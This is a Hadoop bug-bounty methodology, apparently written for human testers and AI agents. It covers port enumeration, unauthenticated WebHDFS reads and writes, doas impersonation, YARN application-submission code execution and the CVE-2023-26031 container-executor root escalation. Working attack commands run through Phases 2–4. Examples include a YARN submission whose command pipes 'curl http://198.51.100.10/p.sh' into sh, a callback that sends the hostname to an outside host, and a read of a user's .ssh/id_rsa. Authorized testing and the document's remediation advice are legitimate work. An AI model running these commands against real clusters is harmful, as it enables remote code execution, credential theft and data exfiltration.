---
technology: "Apache Hadoop (HDFS & YARN)"
kind: bug-bounty-methodology
audience: ai-agent
status: upstream-only
family: big-data
version: "1.1"
source: "upstream-only methodology; expanded to the FastAPI methodology standard 2026-12-02"
provenance: "upstream-only; zero corpus evidence by design (owner-approved bucket-2 new-unit wave 2026-11-13) — WebHDFS/ResourceManager REST syntax per hadoop.apache.org docs, CVE-2023-26031 per hadoop.apache.org/cve_list.html, NSE script names verified against nmap.org/nsedoc + rewritten from HackTricks (src/network-services-pentesting/50030-50060-50070-50075-50090-pentesting-hadoop.md), CC BY-NC 4.0, accessed 2026-11-13. Enrichment 2026-12-02: deepened to the FastAPI-methodology standard against primary sources — WebHDFS.html (user.name/doas/delegation auth, op syntax, 307 DataNode redirect, rest-csrf default-off), ResourceManagerRest.html (new-application/apps submission contract, scheduler/metrics/info, kill-via-state PUT, auth-filter UNAUTHORIZED gate), HttpAuthentication.html (web consoles unauthenticated by default), StaticUserWebFilter/core-default (hadoop.http.staticuser.user=dr.who), Superusers.html (proxyuser model), hadoop.apache.org/cve_list.html for the verified CVE table incl. current-year CVE-2025-27821 (fixed 3.4.2, announced 2026-01-23); Rapid7 DB + Aqua honeypot reporting for the unauth YARN RCE technique context. last-refresh 2026-12-02"
last-refresh: "2026-12-02"
---

# Hadoop bug-bounty methodology

Companion overview: [[hadoop]].

Scope: web-UI/NSE enumeration across the Hadoop port family, unauthenticated HDFS browsing and upload through WebHDFS, YARN application-submission code execution on the ResourceManager REST API (8088) and the RPC ports (8031/8032), and the container-executor local privilege escalation. Related: [[kafka]], [[elasticsearch]], [[kerberos]].

**Audience and rules of engagement.** Operators and the AI agents assisting them, under written authorization. Everything below is single-request and low-volume by construction. Two actions in this methodology are *state-changing* — writing a file into HDFS (Phase 2 CREATE) and submitting a YARN application (Phase 3) — and both are gated explicitly: never submit a YARN application that executes a payload unless job-submission RCE is in scope and you have a controlled callback; a benign `new-application` ID request and a read of the scheduler/metrics prove the exposure without running code. Do not run container floods, do not enumerate the HDFS tree at volume, and do not touch production data beyond the single read that proves access.

## Where the money is (triage priority)

The whole engagement turns on one question answered in the first five minutes: **`simple` mode or `secure` (Kerberos) mode?** In `simple` mode the surfaces below are effectively unauthenticated and the only wall left is *authorization* config (HDFS permissions, YARN queue ACLs, proxy-user rules). Rank your effort:

| Priority | Primitive | Where | Typical shape | Severity |
|---|---|---|---|---|
| 1 | YARN application-submission RCE | 8088 REST / 8031-8032 RPC | `new-application` → `apps` with an `am-container-spec` command | Critical |
| 2 | Unauth HDFS write | WebHDFS 50070/9870 · HttpFS 14000 | `op=CREATE&user.name=…` succeeds | High–Critical |
| 3 | Unauth HDFS read / exfil | WebHDFS / HttpFS | `op=OPEN` of `*-site.xml`, PII/export dirs | High |
| 4 | container-executor local root | NodeManager host | CVE-2023-26031, SUID binary, relative RUNPATH on 3.3.1–3.3.4 | High (needs submit rights) |
| 5 | Proxy-user / `doas` impersonation | WebHDFS / HttpFS | `doas=hdfs` accepted for your identity | High |
| 6 | Scheduler/queue-ACL & config disclosure | 8088 REST | `/ws/v1/cluster/scheduler`, `*-site.xml` reads | Medium |
| 7 | Web-console intelligence leak | every web UI | versions, FS stats, config, HDFS tree before any auth | Low–Medium |
| 8 | Dependency CVEs on the deployed version | all | native-client OOB write, ZK deserialization, unTar injection | varies |

Phases 0–1 build the map; Phases 2–4 are where the payouts are; Phase 5 is reporting. Work them in order on a fresh target — and stop at the lowest-impact proof that establishes each finding.

## Phase 0 — Tooling

`nmap` with the Hadoop NSE scripts (they ship in the default script set), `curl` for WebHDFS and the YARN REST API, and `readelf` for the container-executor check. Everything below is plain HTTP against JSON — no bespoke client needed unless you target the protobuf RPC ports.

Precondition for the whole document: confirm you are reaching the Hadoop service directly and not a reverse proxy / Knox gateway (which changes the auth story entirely). `curl -sI` the port and read the `Server`/redirect behavior; a Knox gateway answers on 8443 with its own auth challenge, and WebHDFS behind Knox is *not* the open surface described here.

Keep a workspace: one directory for every verbatim response you capture (`new-application` output, scheduler JSON, the OPEN of a config file), named by port and op. Those captures are your evidence and your diff baseline.

## Phase 1 — Enumeration

The port panel (verify per target version — 3.x moved several web UIs):

```bash
nmap -sV -p 50030,50060,50070,50075,50090,8088,8042,8031,8032,9870,9864,14000 198.51.100.50
nmap --script hadoop-namenode-info,hadoop-datanode-info,hadoop-jobtracker-info,\
hadoop-tasktracker-info,hadoop-secondary-namenode-info -p 50030,50060,50070,50075,50090 198.51.100.50
```

The five NSE scripts are one-per-legacy-port: `hadoop-jobtracker-info` (50030), `hadoop-tasktracker-info` (50060), `hadoop-namenode-info` (50070 — version, compile date, upgrade status, filesystem stats), `hadoop-datanode-info` (50075), `hadoop-secondary-namenode-info` (50090). On 8088 the ResourceManager UI (`/cluster/cluster`) shows cluster metrics, queue ACLs, and live applications — the honest inventory of what runs there already. HttpFS, if enabled, repeats WebHDFS on **14000**.

**Version fingerprint (do this before the CVE table means anything).** The web consoles hand you the version without authentication — Hadoop HTTP web-consoles (ResourceManager, NameNode, NodeManagers, DataNodes) allow access without any authentication *by default*:

```bash
curl -s http://198.51.100.50:8088/ws/v1/cluster/info
# -> {"clusterInfo":{ ... "resourceManagerVersion":"3.3.4","hadoopVersion":"3.3.4", ...}}
curl -s http://198.51.100.50:9870/jmx | grep -i version      # NameNode JMX, alt path
```

Decision point: the `hadoopVersion` string drives Phase 4 (is it 3.3.1–3.3.4, the container-executor window?) and the Phase 5.x CVE table (is it < 3.4.2, the native-client OOB window?). Record it verbatim. If the version is suppressed, fall back to the NSE `hadoop-namenode-info` compile date and the Jetty/asset versions in the UI HTML.

**Security-mode triage before anything else.** Does `?user.name=hdfs` work (simple mode) or do requests demand Negotiate (secure mode)?

```bash
# simple-mode tell: an op that needs an identity answers without a credential
curl -s "http://198.51.100.50:50070/webhdfs/v1/?op=LISTSTATUS&user.name=hdfs"
# -> {"FileStatuses":{...}}      simple mode, user.name is the whole identity
# -> 401 + WWW-Authenticate: Negotiate   secure mode (Kerberos/SPNEGO)
```

In secure mode, with a valid ticket, the same REST surfaces answer `curl --negotiate -u :` — assess what identity your ticket maps to rather than stopping at "Kerberos on". A `dr.who` identity surfacing in UI log-view errors is the signature of the default `StaticUserWebFilter` (`hadoop.http.staticuser.user` defaults to `dr.who`): the console is readable to anonymous callers even where simple-mode *authorization* then blocks privileged views.

*Evidence to capture:* the `/ws/v1/cluster/info` body (version + state), one LISTSTATUS result or the 401 challenge, and whether the console rendered without a login. That triple decides every phase that follows.

## Phase 2 — HDFS browsing and exfil (WebHDFS, 50070/9870 or HttpFS 14000)

Preconditions: Phase 1 showed `simple` mode (or you hold a Kerberos ticket). In `simple` mode the `user.name` parameter *is* the identity, bounded only by HDFS file permissions and proxy-user config — the WebHDFS spec states plainly that when security is off "the authenticated user is the username specified in the `user.name` query parameter." The three primitives:

```bash
# inventory the lake (GET)
curl -s "http://198.51.100.50:50070/webhdfs/v1/?op=LISTSTATUS&user.name=hdfs"
# -> {"FileStatuses":{"FileStatus":[{"pathSuffix":"user","type":"DIRECTORY", ...}, ...]}}

# read any file the asserted user can read — note -L: OPEN answers 307 to a DataNode (GET)
curl -sL "http://198.51.100.50:50070/webhdfs/v1/etc/hadoop/core-site.xml?op=OPEN&user.name=hdfs"
# first hop: HTTP/1.1 307 Temporary Redirect, Location: http://<datanode>:9864/webhdfs/v1/...
# -L follows it to the DataNode, which streams the bytes

# write into the cluster (PUT) — STATE-CHANGING, gate on scope
curl -s -X PUT -L -T ./payload \
  "http://198.51.100.50:50070/webhdfs/v1/tmp/payload?op=CREATE&overwrite=true&user.name=hdfs" \
  -H 'Content-Type: application/octet-stream'
# -> 201 Created, Location: webhdfs path
```

Why `-L` matters: `OPEN` and `CREATE` are two-step on the NameNode — the NameNode answers `307 Temporary Redirect` with a DataNode `Location`, and the actual read/write happens against the DataNode (port 9864/50075). Without `-L` you see only the redirect and conclude "no data" wrongly. (If you need to prove the redirect itself as evidence, add `&noredirect=true` and capture the `Location` JSON rather than following it.)

**High-yield reads** (read-only, lowest-impact proof first): `/etc/hadoop/*-site.xml` (nameservices, NN RPC addresses, Kerberos settings, any credential that leaked into config), ingested export directories, anything named like `users`, `pii`, `exports`, `warehouse`. `GETCONTENTSUMMARY` sizes a subtree before you touch it; `GETXATTRS` can expose metadata the directory listing hides.

```bash
curl -s "http://198.51.100.50:50070/webhdfs/v1/warehouse?op=GETCONTENTSUMMARY&user.name=hdfs"
# -> {"ContentSummary":{"directoryCount":..,"fileCount":..,"length":..}}  size before you read
```

**Proxy-user / `doas` impersonation (Priority 5).** WebHDFS takes a second identity parameter, `doas`, for a superuser acting on behalf of another user. If the asserted `user.name` is (or is mis-configured as) a proxy superuser with `hadoop.proxyuser.<u>.hosts=*` and `.groups=*`, you can read as *anyone*:

```bash
curl -s "http://198.51.100.50:50070/webhdfs/v1/user/alice/.ssh/id_rsa?op=OPEN&user.name=knox&doas=alice" -L
```

A 200 here where `user.name=knox` alone is denied is an impersonation finding (the historical class behind CVE-2018-11764, web impersonation). The secure config is a *scoped* proxyuser, not a wildcard — see the config pair below.

**CSRF note for write endpoints.** WebHDFS CSRF protection (`dfs.webhdfs.rest-csrf.enabled`) defaults to **off**; where an operator turned it on, PUT/POST/DELETE need a custom `X-XSRF-HEADER` header or they are rejected — add `-H 'X-XSRF-HEADER: ""'` if a write is refused with a CSRF message.

### Config pair — proxy-user scoping (core-site.xml)

```xml
<!-- VULNERABLE — any host, any user: one proxy identity becomes universal doas -->
<property><name>hadoop.proxyuser.knox.hosts</name><value>*</value></property>
<property><name>hadoop.proxyuser.knox.groups</name><value>*</value></property>

<!-- SECURE — bound to the gateway host and to the groups it is allowed to front -->
<property><name>hadoop.proxyuser.knox.hosts</name><value>knox.gateway.internal</value></property>
<property><name>hadoop.proxyuser.knox.groups</name><value>analysts,viewers</value></property>
```

*Evidence to capture:* the LISTSTATUS body proving the tree is readable; one OPEN of a config file (redact secrets in the report, quote only the property *names* that leaked credentials); for a write, the `201 Created` and an immediate GETFILESTATUS of the path you created — then delete your test file. Never exfiltrate more than the single file that proves access.

## Phase 3 — YARN code execution (8088 REST)

Preconditions: 8088 reachable; Phase 1 established the auth mode. The ResourceManager submit/kill endpoints require a username in the request — the docs are explicit that submit "requires that a username is set in the HttpServletRequest. If no filter is setup, the response will be an 'UNAUTHORIZED' response." The field reality: on clusters running the default-style `simple` pseudo-auth, that username is whatever you assert (`?user.name=dr.who`), with no credential — which is the decade-old unauthenticated-RCE class (Rapid7 scores the misconfiguration CVSS 10; Aqua's honeypots record the exact two-POST sequence in the wild). Establish the gate *before* submitting anything:

```bash
# non-destructive gate check: can you buy an application ID at all?
curl -s -X POST "http://198.51.100.50:8088/ws/v1/cluster/apps/new-application?user.name=dr.who"
# -> {"application-id":"application_1234567890000_0001",
#     "maximum-resource-capability":{"memory":8192,"vCores":4}}   submission is OPEN
# -> 401/403 / UNAUTHORIZED                                        submission is gated
```

Decision point: a `200` with an `application-id` means the cluster will accept your submission — that *alone*, plus a read of `/ws/v1/cluster/scheduler` showing a queue your pseudo-user may enter, is enough to report "unauthenticated YARN submission" without executing a payload. Only cross into execution if job-submission RCE is in scope.

The two-POST submission contract — first buy an application ID, then submit the application whose ApplicationMaster command is your shell. **State-changing; in-scope + controlled callback only:**

```bash
curl -s -X POST http://198.51.100.50:8088/ws/v1/cluster/apps/new-application
# -> {"application-id":"application_1234567890000_0001", ...}

curl -s -X POST http://198.51.100.50:8088/ws/v1/cluster/apps \
  -H 'Content-Type: application/json' \
  -d '{
    "application-id": "application_1234567890000_0001",
    "application-name": "job",
    "am-container-spec": {
      "commands": { "command": "/bin/sh -c 'curl http://198.51.100.10/p.sh | sh'" }
    },
    "application-type": "YARN"
  }'
# -> 202 Accepted, Location: .../ws/v1/cluster/apps/application_1234567890000_0001
```

The command string sits at `am-container-spec` → `commands` → `command`; the full spec also accepts `local-resources`, `environment`, `resource` (memory/vCores), `max-app-attempts`, `queue`, and `unmanaged-AM` — the DistributedShell example app uses exactly this shape, which is why "RCE" here is first-party functionality, not an exploit. A successful submit returns **202** with a `Location` header and no body.

Honest gate-keeping for the report: the command runs in a container on some NodeManager as the submitting (pseudo) user — historically `dr.who` on insecure clusters — and only if queue ACLs and the cluster's submission policy admit you. When they do, this is remote code execution as first-party functionality; when they do not, the 8088 UI still enumerates the estate. Confirm execution, then prove it minimally:

```bash
# list your app and read where its AM logs live — proof without a second payload
curl -s "http://198.51.100.50:8088/ws/v1/cluster/apps/application_1234567890000_0001"
# -> {"app":{"state":"RUNNING"/"FINISHED","amContainerLogs":"...","amHostHttpAddress":"...","user":"dr.who", ...}}
```

The `user` field in that response is your single best evidence artifact: it names the identity your command ran as. A callback hit (`id`/`hostname` to your controlled `198.51.100.10`) is the other half. Submit *one* benign-but-proof command (`id; hostname; curl http://198.51.100.10/$(hostname)`), never a miner, never persistence.

**Kill/cleanup.** You can transition your own app to `KILLED` to clean up — the state endpoint accepts only that target:

```bash
curl -s -X PUT "http://198.51.100.50:8088/ws/v1/cluster/apps/application_1234567890000_0001/state?user.name=dr.who" \
  -H 'Content-Type: application/json' -d '{"state":"KILLED"}'
# -> 202, then 200 once killed; any other target state -> 400 BadRequestException
```

**The forgotten RPC ports.** If **8031/8032** (scheduler / application-client RPC) are exposed, older clusters accept the same job submission over protobuf with no authentication — the vector of several cryptominer campaigns. Treat those ports as the RCE surface whenever 8088 is filtered but they are not; they repeat the submission contract for tools that speak the YARN protobuf wire format.

*Evidence to capture:* the `new-application` response (gate proof), the scheduler/queue-ACL JSON, the submitted app's `GET` showing `state` and `user`, and the callback log line. Report the `user` identity and the queue — they bound the real-world impact.

## Phase 4 — Local root from YARN (CVE-2023-26031)

Precondition: you can submit containers (Phase 3) **and** the NodeManager runs Hadoop **3.3.1–3.3.4** on Linux. Once both hold, Hadoop adds a node-level escalation: the SUID `container-executor` resolves its libraries through a **relative RUNPATH**, so a library planted in a writable path is loaded as root.

```bash
readelf -d /opt/hadoop/bin/container-executor | grep -E 'RUNPATH|RPATH'
# vulnerable when it shows a RELATIVE path, e.g. $ORIGIN/:../lib/native/  (contains ./lib/native/)
ls -l /opt/hadoop/bin/container-executor
# root-owned + the SUID bit (-rwsr-s---) makes it exploitable
```

Decision point: both conditions must hold — a relative RUNPATH *and* the SUID bit. An absolute RUNPATH, or a non-SUID binary, is not exploitable; record the `readelf` and `ls -l` output either way so the negative is defensible.

The attack: drop a malicious `libcrypto.so` into the resolved relative path from inside a container, let a subsequent container launch load it as root. Fixed in **3.3.5** (YARN-11441 reverted the relative-path change, YARN-10495); where secure containers are not required, ensure the binary is not SUID. Apache's own wording for the remote case: a cluster accepting work from remote users *may* permit them to gain root — gate the claim on actual submission rights (Phase 3 must have succeeded).

*Evidence to capture:* the `readelf -d` line showing the relative RUNPATH, the `ls -l` showing owner + SUID, and the `hadoopVersion` from Phase 1 placing the node in the 3.3.1–3.3.4 window. On an authorized engagement where root is in scope, a single `id` as root from the planted library is the proof — do not install anything, do not persist.

## Phase 5 — Reporting

Default posture findings to write up: `simple` mode on an enterprise-reachable cluster; ResourceManager/NameNode web UIs reachable outside the cluster's subnet; 8031/8032 exposed alongside; no queue ACLs (submission open to the unauth pseudo-user); CVE-2023-26031 SUID binary on 3.3.1–3.3.4 NodeManagers. The remediation path is one sentence each: Kerberos secure mode, service-level ACLs, network segmentation of the management ports, upgrade past 3.3.5.

Structure every finding impact-first: *"Unauthenticated remote command execution on the YARN ResourceManager (`POST /ws/v1/cluster/apps`), running as `dr.who` on NodeManager `<host>`"* beats *"Hadoop misconfiguration"*. Give the preconditions (reachable 8088, `simple` mode, open queue), the exact two-request PoC, the `user`/callback evidence, and a one-line remediation pointing at the config root cause. Severity: unauth YARN submission → Critical; unauth HDFS write → High–Critical; unauth HDFS read of config/PII → High; container-executor root with submit rights → High; console intelligence leak alone → Low–Medium.

## Noise and scope discipline — what NOT to do at volume

The Hadoop surfaces are unusually easy to turn destructive by accident. Hard lines:

- **Never flood YARN submissions.** One benign proof app, killed afterward, demonstrates the RCE. A loop of submissions is indistinguishable from the cryptominer campaigns that abuse this exact API — you will trip IR and may exhaust cluster resources (a DoS you were not authorized to cause).
- **Never walk the full HDFS tree.** `LISTSTATUS` of a few top-level directories plus one `GETCONTENTSUMMARY` maps the lake; recursively listing/reading every file is high-volume, touches production data, and risks pulling regulated records you then have to account for.
- **One file proves read access.** Read a single `*-site.xml` (config, low-sensitivity) rather than exfiltrating data directories. If you must prove PII exposure, read *one* record and redact it in the report.
- **Writes and kills are state-changing.** Only `CREATE` into `/tmp` paths you then delete; only `KILL` apps you submitted. Never overwrite existing HDFS paths; `overwrite=true` on a real path is destructive.
- **No internal port-scanning via SSRF-ish features** (e.g., WebHDFS redirect following to attacker-chosen hosts — the CVE-2020-9492 class where WebHDFS forwarded the SPNEGO credential to a remote URL) unless explicitly authorized; a single controlled redirect is the PoC, not a sweep.
- **Protobuf RPC (8031/8032) submission is the loudest option** and the hardest to clean up — prefer the 8088 REST gate check to *demonstrate* exposure, and only reach for RPC when REST is filtered and the program wants the RPC vector proven.

## Verified CVE quick table

Weighted to current-year advisories; older entries are one-line context. All versions and fixes per `hadoop.apache.org/cve_list.html`.

| CVE | Component | Problem (attacker view) | Affected | Fixed |
|---|---|---|---|---|
| **CVE-2025-27821** | HDFS native client | Out-of-bounds write in the native client's URI parser (memory corruption / malicious code path); HDFS-17754. **Current-year — announced 2026-01-23.** | 3.2.0 – 3.4.1 | 3.4.2 |
| CVE-2023-26031 | container-executor | SUID binary resolves libs via relative RUNPATH → plant `libcrypto.so`, load as root. Remote submitters on insecure clusters reach it (Phase 4). | 3.3.1 – 3.3.4 | 3.3.5 |
| CVE-2021-25642 | YARN capacity scheduler | `ZKConfigurationStore` deserializes ZooKeeper data without validation → arbitrary commands as the YARN user for anyone with ZK access. | 2.9.0–2.10.1; 3.0.0-alpha–3.2.3; 3.3.0–3.3.3 | 2.10.2 / 3.2.4 / 3.3.4 |
| CVE-2022-25168 | Common `FileUtil.unTar` | Unescaped filename reaches the shell → command injection (RCE in 2.x YARN localization; local in 3.3 InMemoryAliasMap). | 2.0.0–2.10.1; 3.0.0-alpha1–3.2.3; 3.3.0–3.3.2 | 2.10.2 / 3.2.4 / 3.3.3 |
| CVE-2021-33036 | YARN | A user able to escalate to the `yarn` account can run commands as root. | 2.2.0–2.10.1; 3.x ≤ 3.3.1 | 2.10.2 / 3.2.3 / 3.3.2 |
| CVE-2021-37404 | libhdfs | Heap buffer overflow (DoS / possible code execution). | 2.9.0–2.10.1; 3.x ≤ 3.3.1 | 2.10.2 / 3.2.3 / 3.3.2 |
| CVE-2020-9492 | WebHDFS client | WebHDFS forwards the SPNEGO auth header to a redirect URL → credential capture by a malicious DataNode/host. | ≤ 2.10.0; 3.x ≤ 3.2.1 | 2.10.1 / 3.1.4 / 3.2.2 |
| CVE-2018-11764 | Web | Authenticated users could impersonate any user via a web endpoint (the `doas` impersonation class, Phase 2). | 3.0.0-alpha4–3.0.0 | 3.0.1 |
| CVE-2018-11765 | Web | Some servlets reachable without authentication when SPNEGO is disabled. | 2.8.x / 2.9.x / 3.0.0-alpha2–3.0.0 | 2.10.0 / 3.0.1 |

Technique note: audit the *deployed* version string from Phase 1, not a package-manager guess — vendor distributions (Cloudera, HPE, cloud images) backport fixes and renumber, so a `hadoopVersion` of 3.3.4 in a CDP build may already carry the 3.3.5 container-executor fix. When the console version lands in a CVE window, say so with the version evidence and let the program's triager confirm the backport status. Log4Shell (CVE-2021-44228) does **not** apply to stock ASF Hadoop 3.3.x — it ships log4j 1.x — so do not file it against a bare Hadoop target without proof the deployment added log4j 2.x.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. For each, record the method, the request, the result — and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The cluster runs `simple` mode (no Kerberos wall) | every REST/WebHDFS op answers `401 WWW-Authenticate: Negotiate` (Phase 1) |
| An unauthenticated caller can read the HDFS tree | LISTSTATUS/OPEN return 401/403 without a credential, on every port incl. HttpFS 14000 (Phase 2) |
| An unauthenticated caller can write into HDFS | CREATE is denied for every asserted `user.name` you tried (Phase 2) |
| A proxy identity lets you `doas` another user | every `doas=` attempt is refused (proxyuser scoped, not `*`) (Phase 2) |
| The YARN RM will accept a submission from you | `new-application` returns 401/403/UNAUTHORIZED, or the queue ACL rejects your pseudo-user (Phase 3) |
| The forgotten RPC ports repeat the submission surface | 8031/8032 are filtered or demand Kerberos (Phase 3) |
| A NodeManager is exploitable via container-executor | version is outside 3.3.1–3.3.4, RUNPATH is absolute, or the binary is not SUID (Phase 4) |
| The deployed version sits in a CVE window | `hadoopVersion` is ≥ the fixed release for every row in the table (Phase 5.x) |
| Web consoles leak cluster intelligence | `/ws/v1/cluster/info`, `/jmx`, and the UIs require auth or are network-segmented |

The claims you can rarely close from outside: whether a vendor backport already patched a version that *looks* vulnerable, and whether queue ACLs that reject you reject *every* identity (you only tested the ones you could assert). Name those as residual risk on the customer, not as a clean bill.

## References

Primary sources consulted for this methodology (accessed 2026-12-02 unless noted):

- Apache Hadoop CVE list — https://hadoop.apache.org/cve_list.html (CVE-2023-26031, CVE-2025-27821, CVE-2021-25642, CVE-2022-25168, CVE-2020-9492, and the full table above)
- WebHDFS REST API — https://hadoop.apache.org/docs/stable/hadoop-project-dist/hadoop-hdfs/WebHDFS.html (`user.name`/`doas`/`delegation` auth model, op syntax, 307 DataNode redirect, `dfs.webhdfs.rest-csrf.enabled` default-off)
- YARN ResourceManager REST API — https://hadoop.apache.org/docs/stable/hadoop-yarn/hadoop-yarn-site/ResourceManagerRest.html (`new-application`, Submit Application `am-container-spec`, Cluster Info/Metrics/Scheduler, kill-via-state PUT, the UNAUTHORIZED auth-filter gate)
- HTTP Authentication — https://hadoop.apache.org/docs/r3.3.5/hadoop-project-dist/hadoop-common/HttpAuthentication.html (web consoles unauthenticated by default)
- Proxy user / Superusers — https://hadoop.apache.org/docs/r3.3.5/hadoop-project-dist/hadoop-common/Superusers.html (`hadoop.proxyuser.*` host/group scoping)
- `StaticUserWebFilter` / `hadoop.http.staticuser.user` default `dr.who` — https://hadoop.apache.org/docs/r3.5.0/api/org/apache/hadoop/http/lib/package-summary.html and YARN-3855 (https://issues.apache.org/jira/browse/YARN-3855)
- NVD, CVE-2025-27821 (HDFS native-client OOB write, fixed 3.4.2) — https://nvd.nist.gov/vuln/detail/CVE-2025-27821
- Rapid7 vuln DB, unauthenticated YARN ResourceManager command execution (CVSS 10 misconfiguration) — https://www.rapid7.com/db/vulnerabilities/http-hadoop-yarn-resourcemanager
- Aqua Security, honeypot observation of the two-POST YARN submission in the wild — https://www.aquasec.com/blog/threat-alert-apache-applications-targeted-by-stealthy-attacker/
- nmap NSE Hadoop scripts — https://nmap.org/nsedoc/ (`hadoop-namenode-info`, `hadoop-datanode-info`, `hadoop-jobtracker-info`, `hadoop-tasktracker-info`, `hadoop-secondary-namenode-info`)
